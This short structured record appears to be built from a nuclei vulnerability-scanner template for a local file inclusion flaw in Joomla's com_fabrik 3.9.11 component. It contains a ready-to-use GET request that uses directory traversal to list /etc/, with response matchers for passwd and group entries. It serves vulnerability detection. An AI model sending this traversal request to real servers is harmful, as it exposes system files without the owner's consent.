# Slot: 4b3ffb13caf1b17e
## Domain
security/nuclei/high

## Invariant
Joomla! com_fabrik 3.9.11 - Local File Inclusion

## Context
tags: joomla, lfi, edb, vuln
cwe: CWE-22
provenance: nuclei-templates/http/vulnerabilities/joomla/joomla-com-fabrik-lfi.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_fabrik&task=plugin.pluginAjax&plugin=image&g=element&method=onAjax_files&folder=../../../../../../../../../../../../../../../etc/']

## Gate
- word part=body values=['"value":"passwd"', '"value":"group"', '"disable":false'] cond=and
- status part=body values=[200] cond=or

## Embedding
+Ob7Ahr0+fjv7Az8/PkRAOoM/PsRBxD08An88gHMCff7/xD28PX6B/0B9vfy8w0CCQEO7AEHBvQaBgUZAhfHFQgE+P72Au3/CCgRCg0A7vn4+u7z+AAFDwMJ+PEh//wF/Qb1f+sK9/AFAP7/EggM8gXoCuUF/vsEDf4V+gQO+g4dD/cNBQDnAv8GDPn/7+IB+AvnCgH8+hPiDgUCEAb1+//w/Sb08PoPCPMDCA30+AcHEQ0U+f76FPbw+vzsDOgAAfIN/PsBAOkkEvYR6f377Pvx8hEKAuAH8wYY+vIB65cG9f7w6gsG8gIPBOvw+/4X9PMQ9P/1CQ0DKQsS3REmA+7/+QESFw0FBv/qCPkMAAr3+xD6FRL/8fsGDg8F/P0b+/YRGAT1EA70DBEC9wcLEfkL8uoU8/sfAPvz/P8Z8aQAIAf1Dg7t9Ar7Dfbz+ggDEhHx+AtAB+0H9wD89wESBwQMAgT9A/zzC9oB9OL+AQ/zDAf++AwJEeb8+gwGAAvp

## Metadata
- source: marked
- severity: high
